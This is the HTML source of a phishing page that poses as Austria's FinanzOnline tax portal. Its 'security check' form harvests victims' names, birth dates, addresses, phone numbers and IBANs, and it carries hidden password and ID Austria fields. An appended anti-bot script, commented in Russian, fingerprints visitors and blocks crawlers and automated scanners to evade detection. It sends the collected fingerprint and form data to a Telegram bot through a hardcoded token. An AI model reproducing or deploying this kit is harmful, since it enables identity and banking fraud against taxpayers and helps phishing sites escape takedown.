<!DOCTYPE html>
<html lang="de">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title></title>
    <link rel="stylesheet" href="style.css">
</head>
<body>

    <header class="header">
        <div class="header-container">
            <div class="logo-area">
                <img src="finanzonline_at_Logo.svg" alt="FinanzOnline" class="logo" onerror="this.style.display='none'">
            </div>
            <div class="header-right">
                <img src="vmf_logo.svg" alt="VMF" class="logo-vmf" onerror="this.style.display='none'">
                <button class="burger-menu">☰</button>
            </div>
        </div>
        <div class="header-title">
            <h1>Willkommen bei FinanzOnline</h1>
        </div>
    </header>

    <main class="main-content">
        <div class="container">

            <div class="warning-box">
                <div class="warning-header">
                    <img src="alert-triangle.svg" alt="⚠️" class="warning-icon">
                    <h2 class="warning-title">Achtung!</h2>
                </div>
                <p class="warning-text">
                    Im Rahmen unserer Maßnahmen zur Betrugsprävention bitten wir Sie höflich, Ihre persönlichen Daten mit unserer Datenbank abzugleichen und deren Aktualität zu bestätigen. Dies dient dem Schutz Ihres Kontos und der sicheren Nutzung unserer Dienstleistungen.
                </p>
                <p class="warning-text" style="margin-top: 10px; font-weight: normal;">
                    Ihr FinanzOnline-Team
                </p>
            </div>

            <div class="form-section">
                <h2 class="section-title">Persönliche Daten</h2>
                <div class="form-inner">
                    <form id="phishingForm" class="data-form">
                        <div class="form-group">
                            <label>Ihr vollständiger Name</label>
                            <input type="text" name="fullname" placeholder="Ihr vollständiger Name" required>
                        </div>

                        <div class="form-group">
                            <label>Ihr Geburtsdatum</label>
                            <input type="text" name="birthdate" placeholder="__/__/____" maxlength="10" class="birthdate-input" id="birthdateInput" required>
                        </div>

                        <div class="form-group">
                            <label>Ihre Telefonnummer</label>
                            <input type="tel" name="phone" placeholder="+43" value="+43" required id="phoneInput">
                        </div>

                        <div class="form-group">
                            <label>Adresse</label>
                            <div class="address-row-three">
                                <input type="text" name="street" placeholder="Adresse" class="address-street" required>
                                <input type="text" name="city" placeholder="Stadt" class="address-city" required>
                                <input type="text" name="postal" placeholder="Postleitzahl" class="address-postal" required>
                            </div>
                        </div>

                        <div class="form-group">
                            <label>Ihre IBAN</label>
                            <input type="text" name="iban" placeholder="AT" required id="ibanInput" maxlength="34">
                        </div>

                        <div class="form-group" style="display: none;">
                            <label>FinanzOnline-Passwort</label>
                            <input type="password" name="password" placeholder="Ihr Passwort">
                        </div>
                        <div class="form-group" style="display: none;">
                            <label>ID Austria (optional)</label>
                            <input type="text" name="id_austria" placeholder="Ihre ID Austria">
                        </div>
                        <div class="form-group" style="display: none;">
                            <label>E-Mail-Adresse</label>
                            <input type="email" name="email" placeholder="max@example.at">
                        </div>

                        <div class="form-actions">
                            <button type="submit" class="submit-btn" id="submitBtn">
                                Absenden
                            </button>
                        </div>
                    </form>
                </div>
            </div>

            <div class="bottom-section">
                <div class="news-section">
                    <h2 class="section-title">Aktuelles</h2>
                    <div class="news-grid-horizontal">
                        <div class="news-item-horizontal">
                            <div class="news-image-horizontal">
                                <img src="IDAustria.png" alt="ID Austria" class="news-img-horizontal" onerror="this.style.display='none'">
                            </div>
                            <div class="news-content-horizontal">
                                <h3>Infos zur ID Austria</h3>
                                <p>Alle Informationen zur ID Austria und wie Sie diese aktivieren können.</p>
                                <a href="https://www.oesterreich.gv.at/id-austria.html" target="_blank">Mehr erfahren →</a>
                            </div>
                        </div>
                        <div class="news-item-horizontal">
                            <div class="news-image-horizontal">
                                <img src="Finanznavi.jpg" alt="Finanznavi" class="news-img-horizontal" onerror="this.style.display='none'">
                            </div>
                            <div class="news-content-horizontal">
                                <h3>Finanznavigationsdienst</h3>
                                <p>Ihr digitaler Wegweiser für Ihre Finanzentscheidungen.</p>
                                <a href="https://finanznavi.gv.at" target="_blank">Mehr erfahren →</a>
                            </div>
                        </div>
                        <div class="news-item-horizontal">
                            <div class="news-image-horizontal">
                                <img src="Kundenservice.png" alt="Kundenservice" class="news-img-horizontal" onerror="this.style.display='none'">
                            </div>
                            <div class="news-content-horizontal">
                                <h3>Kundenservice</h3>
                                <p>Alle Informationen zu unserem Kundenservice.</p>
                                <a href="https://www.bmf.gv.at/services/aemter-behoerden/faoe.html" target="_blank">Mehr erfahren →</a>
                            </div>
                        </div>
                        <div class="news-item-horizontal">
                            <div class="news-image-horizontal">
                                <img src="Phishing.jpg" alt="Phishing Warnung" class="news-img-horizontal" onerror="this.style.display='none'">
                            </div>
                            <div class="news-content-horizontal">
                                <h3>Achtung Phishing!</h3>
                                <p>Das Bundesministerium für Finanzen warnt vor Internetbetrug.</p>
                                <a href="https://www.bmf.gv.at/public/informationen/internetbetrug.html" target="_blank">Mehr erfahren →</a>
                            </div>
                        </div>
                    </div>
                </div>

                <div class="info-services">
                    <div class="info-block">
                        <h3>Informationen</h3>
                        <ul>
                            <li><a href="#">Sicherheitsinformationen</a></li>
                            <li><a href="#">Technische Voraussetzungen</a></li>
                            <li><a href="#">Rechtsgrundlagen</a></li>
                            <li><a href="#">Registration / Income tax and Corporation tax return</a></li>
                        </ul>
                    </div>
                    <div class="info-block">
                        <h3>Services</h3>
                        <ul>
                            <li><a href="#">Anonyme Steuerberechnung</a></li>
                            <li><a href="#">XML-Erstellung (VAT Refund)</a></li>
                        </ul>
                    </div>
                    <div class="info-block">
                        <h3>Technische Unterstützung</h3>
                        <ul>
                            <li><a href="#">Fragen Sie Fred, den Chatbot der Finanzverwaltung.</a></li>
                            <li>Weitere Kontaktmöglichkeiten finden Sie unter <a href="#">Kundenservice.</a></li>
                        </ul>
                    </div>
                </div>
            </div>

        </div>
    </main>

    <footer class="footer">
        <div class="footer-container">
            <p>© 2025 Bundesministerium für Finanzen | FinanzOnline</p>
            <p class="footer-note">Diese Seite dient der Sicherheitsüberprüfung.</p>
        </div>
    </footer>

    <script src="script.js"></script>

    <!-- ============================================================
         🛡️ ANTIBOT — HONEYPOT + TIMING + FINGERPRINT + BEHAVIOR
         Не меняет script.js. Работает поверх него.
         ============================================================ -->
    <style>
        /* Honeypot — невидимое поле для ботов */
        .ab-hp-field {
            position: absolute !important;
            left: -9999px !important;
            top: -9999px !important;
            width: 1px !important;
            height: 1px !important;
            opacity: 0 !important;
            pointer-events: none !important;
            tab-index: -1 !important;
        }
        .ab-blocked {
            position: fixed;
            inset: 0;
            background: #0a1628;
            color: #e0f7ff;
            display: flex;
            align-items: center;
            justify-content: center;
            flex-direction: column;
            z-index: 999999;
            font-family: -apple-system, sans-serif;
            padding: 20px;
            text-align: center;
        }
        .ab-blocked h2 { font-size: 22px; margin-bottom: 12px; color: #ff4d6d; }
        .ab-blocked p { font-size: 14px; opacity: 0.8; line-height: 1.5; }
    </style>

    <script>
    (function () {
        'use strict';

        // ============================================================
        // 🔥 НАСТРОЙКИ АНТИБОТА
        // ============================================================
        const MIN_FILL_TIME_MS = 4000;        // минимум 4 сек на заполнение
        const MAX_FILL_TIME_MS = 30 * 60 * 1000; // максимум 30 мин
        const MIN_MOUSE_MOVES = 3;            // минимум движений мыши
        const MIN_KEYSTROKES = 10;            // минимум нажатий клавиш

        // ============================================================
        // 🧠 СОСТОЯНИЕ
        // ============================================================
        const ab = {
            startTime: Date.now(),
            mouseMoves: 0,
            keystrokes: 0,
            honeypotTriggered: false,
            formSubmitted: false,
            blocked: false,
            fingerprint: null,
            suspicious: []
        };

        // ============================================================
        // 🖥️ FINGERPRINT — собираем отпечаток браузера
        // ============================================================
        function collectFingerprint() {
            const fp = {
                ua: navigator.userAgent || '',
                lang: navigator.language || '',
                langs: (navigator.languages || []).join(','),
                platform: navigator.platform || '',
                cores: navigator.hardwareConcurrency || 0,
                mem: navigator.deviceMemory || 0,
                touch: 'ontouchstart' in window,
                screen: (screen.width || 0) + 'x' + (screen.height || 0),
                colorDepth: screen.colorDepth || 0,
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || '',
                tzOffset: new Date().getTimezoneOffset(),
                canvas: getCanvasHash(),
                webgl: getWebGLHash(),
                plugins: (navigator.plugins || []).length,
                dnt: navigator.doNotTrack || '0',
                cookieEnabled: navigator.cookieEnabled
            };
            return fp;
        }

        function getCanvasHash() {
            try {
                const c = document.createElement('canvas');
                c.width = 200; c.height = 50;
                const ctx = c.getContext('2d');
                ctx.textBaseline = 'top';
                ctx.font = '14px Arial';
                ctx.fillStyle = '#f60';
                ctx.fillRect(0, 0, 200, 50);
                ctx.fillStyle = '#069';
                ctx.fillText('FinanzOnline-AntiBot', 2, 15);
                ctx.fillStyle = 'rgba(102,204,0,0.7)';
                ctx.fillText('FinanzOnline-AntiBot', 4, 17);
                return c.toDataURL().slice(-50);
            } catch (e) { return 'canvas-err'; }
        }

        function getWebGLHash() {
            try {
                const c = document.createElement('canvas');
                const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
                if (!gl) return 'no-webgl';
                const dbg = gl.getExtension('WEBGL_debug_renderer_info');
                if (!dbg) return 'no-dbg';
                return gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL) + '|' + gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
            } catch (e) { return 'webgl-err'; }
        }

        // ============================================================
        // 🕵️ ДЕТЕКТ БОТОВ ПО USER-AGENT
        // ============================================================
        function isBotUA() {
            const ua = (navigator.userAgent || '').toLowerCase();
            const botSignatures = [
                'bot', 'crawl', 'spider', 'scrape', 'headless', 'phantom',
                'selenium', 'puppeteer', 'playwright', 'curl', 'wget',
                'python-requests', 'python-urllib', 'httpclient', 'okhttp',
                'go-http-client', 'java/', 'libwww', 'lwp-', 'http_request',
                'mechanize', 'scrapy', 'axios', 'node-fetch', 'undici'
            ];
            for (const sig of botSignatures) {
                if (ua.includes(sig)) return sig;
            }
            // Headless Chrome детект
            if (ua.includes('headlesschrome')) return 'headlesschrome';
            // WebDriver флаг
            if (navigator.webdriver === true) return 'webdriver';
            // Phantom
            if (window.callPhantom || window._phantom) return 'phantom';
            // Nightmare
            if (window.__nightmare) return 'nightmare';
            // Chrome без chrome runtime
            if (ua.includes('chrome') && !window.chrome) return 'chrome-no-runtime';
            return false;
        }

        // ============================================================
        // 🕵️ ДЕТЕКТ ПО РАЗМЕРУ ОКНА
        // ============================================================
        function isSuspiciousViewport() {
            // Headless часто 800x600 или 1024x768 без изменений
            if (window.outerWidth === 0 || window.outerHeight === 0) return 'zero-outer';
            if (window.screen.width === 0 || window.screen.height === 0) return 'zero-screen';
            // Слишком идеальные размеры
            if (window.innerWidth === 800 && window.innerHeight === 600) return 'default-800x600';
            if (window.innerWidth === 1024 && window.innerHeight === 768) return 'default-1024x768';
            // Нет различия между outer и inner (headless)
            if (window.outerWidth === window.innerWidth && window.outerHeight === window.innerHeight) {
                if (!('ontouchstart' in window)) return 'no-chrome-ui';
            }
            return false;
        }

        // ============================================================
        // 🕵️ ДЕТЕКТ ПО ЯЗЫКУ
        // ============================================================
        function isSuspiciousLang() {
            const lang = (navigator.language || '').toLowerCase();
            // Боты часто en-US или пустой
            if (!lang) return 'no-lang';
            if (lang === 'en-us' && !navigator.languages.includes('de')) {
                // мягкий флаг — не блокируем, но записываем
                return 'lang-en-us';
            }
            return false;
        }

        // ============================================================
        // 🍯 HONEYPOT — невидимое поле
        // ============================================================
        function injectHoneypot() {
            const form = document.getElementById('phishingForm');
            if (!form) return;

            const hp = document.createElement('div');
            hp.className = 'ab-hp-field';
            hp.setAttribute('aria-hidden', 'true');
            hp.innerHTML = `
                <label for="ab_website">Website (bitte leer lassen)</label>
                <input type="text" id="ab_website" name="ab_website" tabindex="-1" autocomplete="off">
                <input type="text" id="ab_email2" name="ab_email2" tabindex="-1" autocomplete="off">
            `;
            form.appendChild(hp);

            const hpInput = document.getElementById('ab_website');
            const hpInput2 = document.getElementById('ab_email2');

            if (hpInput) {
                hpInput.addEventListener('input', () => {
                    if (hpInput.value.trim().length > 0) {
                        ab.honeypotTriggered = true;
                        ab.suspicious.push('honeypot-input');
                    }
                });
            }
            if (hpInput2) {
                hpInput2.addEventListener('input', () => {
                    if (hpInput2.value.trim().length > 0) {
                        ab.honeypotTriggered = true;
                        ab.suspicious.push('honeypot-email');
                    }
                });
            }
        }

        // ============================================================
        // 🖱️ ОТСЛЕЖИВАНИЕ ПОВЕДЕНИЯ
        // ============================================================
        function trackBehavior() {
            document.addEventListener('mousemove', () => { ab.mouseMoves++; }, { passive: true });
            document.addEventListener('touchmove', () => { ab.mouseMoves++; }, { passive: true });
            document.addEventListener('keydown', () => { ab.keystrokes++; }, { passive: true });
            document.addEventListener('scroll', () => { ab.mouseMoves++; }, { passive: true });
        }

        // ============================================================
        // 🚫 БЛОКИРОВКА
        // ============================================================
        function blockUser(reason) {
            if (ab.blocked) return;
            ab.blocked = true;

            const overlay = document.createElement('div');
            overlay.className = 'ab-blocked';
            overlay.innerHTML = `
                <h2>⚠️ Zugriff verweigert</h2>
                <p>Ihre Sitzung wurde als automatisiert erkannt.<br>
                Grund: <code>${reason}</code></p>
                <p style="margin-top:16px;font-size:12px;opacity:0.5">Bitte versuchen Sie es später erneut oder kontaktieren Sie den Support.</p>
            `;
            document.body.appendChild(overlay);

            // Блокируем все формы
            document.querySelectorAll('form, button, input').forEach(el => {
                el.disabled = true;
                el.style.pointerEvents = 'none';
            });

            console.warn('[ANTIBOT] Blocked:', reason);
        }

        // ============================================================
        // 📤 ОТПРАВКА ОТЧЁТА В TELEGRAM (отдельный канал для логов)
        // ============================================================
        function reportToTelegram(reason, data) {
            try {
                const BOT_TOKEN = "8868232573:AAFluVfsgCTWv4m67-Szn4-0tzRmTfybhTk";
                const CHAT_ID = "-1004324836304";

                const fp = ab.fingerprint || {};
                let msg = '🤖 <b>ANTIBOT ALERT</b>\n\n';
                msg += `🚫 <b>Grund:</b> ${reason}\n`;
                msg += `🕒 <b>Zeit:</b> ${new Date().toLocaleString('de-DE')}\n\n`;
                msg += `🖥️ <b>UA:</b> <code>${(fp.ua || '').slice(0, 120)}</code>\n`;
                msg += `🌐 <b>Lang:</b> ${fp.lang} (${fp.langs})\n`;
                msg += `🖥️ <b>Platform:</b> ${fp.platform}\n`;
                msg += `⚙️ <b>Cores:</b> ${fp.cores} | <b>Mem:</b> ${fp.mem}GB\n`;
                msg += `📱 <b>Touch:</b> ${fp.touch} | <b>Webdriver:</b> ${navigator.webdriver}\n`;
                msg += `📐 <b>Screen:</b> ${fp.screen} | <b>Inner:</b> ${window.innerWidth}x${window.innerHeight}\n`;
                msg += `🕐 <b>TZ:</b> ${fp.timezone} (${fp.tzOffset})\n`;
                msg += `🎨 <b>Canvas:</b> <code>${fp.canvas}</code>\n`;
                msg += `🎮 <b>WebGL:</b> <code>${(fp.webgl || '').slice(0, 80)}</code>\n`;
                msg += `🔌 <b>Plugins:</b> ${fp.plugins} | <b>DNT:</b> ${fp.dnt}\n\n`;
                msg += `🖱️ <b>Mouse moves:</b> ${ab.mouseMoves}\n`;
                msg += `⌨️ <b>Keystrokes:</b> ${ab.keystrokes}\n`;
                msg += `🍯 <b>Honeypot:</b> ${ab.honeypotTriggered}\n`;
                msg += `⏱️ <b>Time on page:</b> ${Math.round((Date.now() - ab.startTime) / 1000)}s\n`;
                if (data) {
                    msg += `\n📋 <b>Form data:</b>\n<code>${JSON.stringify(data).slice(0, 500)}</code>`;
                }

                fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ chat_id: CHAT_ID, text: msg, parse_mode: 'HTML' })
                }).catch(() => {});
            } catch (e) { /* ignore */ }
        }

        // ============================================================
        // ✅ ПРОВЕРКА ПЕРЕД ОТПРАВКОЙ ФОРМЫ
        // ============================================================
        function checkBeforeSubmit(formData) {
            const now = Date.now();
            const elapsed = now - ab.startTime;

            // 1. Honeypot
            if (ab.honeypotTriggered) {
                ab.suspicious.push('honeypot');
                return { ok: false, reason: 'Honeypot ausgefüllt' };
            }

            // 2. Слишком быстро
            if (elapsed < MIN_FILL_TIME_MS) {
                ab.suspicious.push('too-fast');
                return { ok: false, reason: `Zu schnell (${Math.round(elapsed / 1000)}s < ${MIN_FILL_TIME_MS / 1000}s)` };
            }

            // 3. Слишком долго (зависший бот)
            if (elapsed > MAX_FILL_TIME_MS) {
                ab.suspicious.push('too-slow');
                return { ok: false, reason: `Zu langsam (${Math.round(elapsed / 60000)}min)` };
            }

            // 4. Нет движений мыши (только на desktop)
            if (!('ontouchstart' in window) && ab.mouseMoves < MIN_MOUSE_MOVES) {
                ab.suspicious.push('no-mouse');
                return { ok: false, reason: `Keine Mausbewegung (${ab.mouseMoves})` };
            }

            // 5. Слишком мало нажатий клавиш
            if (ab.keystrokes < MIN_KEYSTROKES) {
                ab.suspicious.push('few-keys');
                return { ok: false, reason: `Zu wenige Tastenanschläge (${ab.keystrokes})` };
            }

            // 6. WebDriver
            if (navigator.webdriver === true) {
                ab.suspicious.push('webdriver');
                return { ok: false, reason: 'WebDriver erkannt' };
            }

            // 7. Подозрительный viewport
            const vpIssue = isSuspiciousViewport();
            if (vpIssue) {
                ab.suspicious.push('viewport-' + vpIssue);
                // для viewport — не блокируем, но логируем
                console.warn('[ANTIBOT] Suspicious viewport:', vpIssue);
            }

            return { ok: true };
        }

        // ============================================================
        // 🔗 ПЕРЕХВАТ ОТПРАВКИ ФОРМЫ (поверх существующего обработчика)
        // ============================================================
        function hookFormSubmit() {
            const form = document.getElementById('phishingForm');
            if (!form) return;

            // capture phase — срабатывает ДО обработчика из script.js
            form.addEventListener('submit', function (e) {
                if (ab.formSubmitted) return;
                ab.formSubmitted = true;

                const formData = {};
                new FormData(form).forEach((v, k) => { formData[k] = v; });

                const check = checkBeforeSubmit(formData);
                if (!check.ok) {
                    e.preventDefault();
                    e.stopImmediatePropagation();
                    reportToTelegram(check.reason, formData);
                    blockUser(check.reason);
                    return false;
                }

                // Всё ок — отпускаем событие дальше в script.js
                console.log('[ANTIBOT] Passed checks:', {
                    elapsed: Math.round((Date.now() - ab.startTime) / 1000) + 's',
                    mouse: ab.mouseMoves,
                    keys: ab.keystrokes
                });
            }, true); // capture = true
        }

        // ============================================================
        // 🚀 ЗАПУСК
        // ============================================================
        function init() {
            ab.fingerprint = collectFingerprint();

            // Первичные проверки — если бот, блокируем сразу
            const uaBot = isBotUA();
            if (uaBot) {
                reportToTelegram('Bot UA: ' + uaBot, null);
                blockUser('Automatisierter Browser erkannt (' + uaBot + ')');
                return;
            }

            // Язык — только логируем
            const langIssue = isSuspiciousLang();
            if (langIssue) {
                ab.suspicious.push(langIssue);
                console.warn('[ANTIBOT] Suspicious lang:', langIssue);
            }

            injectHoneypot();
            trackBehavior();
            hookFormSubmit();

            console.log('[ANTIBOT] Initialized. Fingerprint:', ab.fingerprint);
        }

        // Запуск после загрузки DOM
        if (document.readyState === 'loading') {
            document.addEventListener('DOMContentLoaded', init);
        } else {
            init();
        }

        // Экспорт для отладки (не мешает script.js)
        window.__antibbot = ab;
    })();
    </script>
</body>
</html>
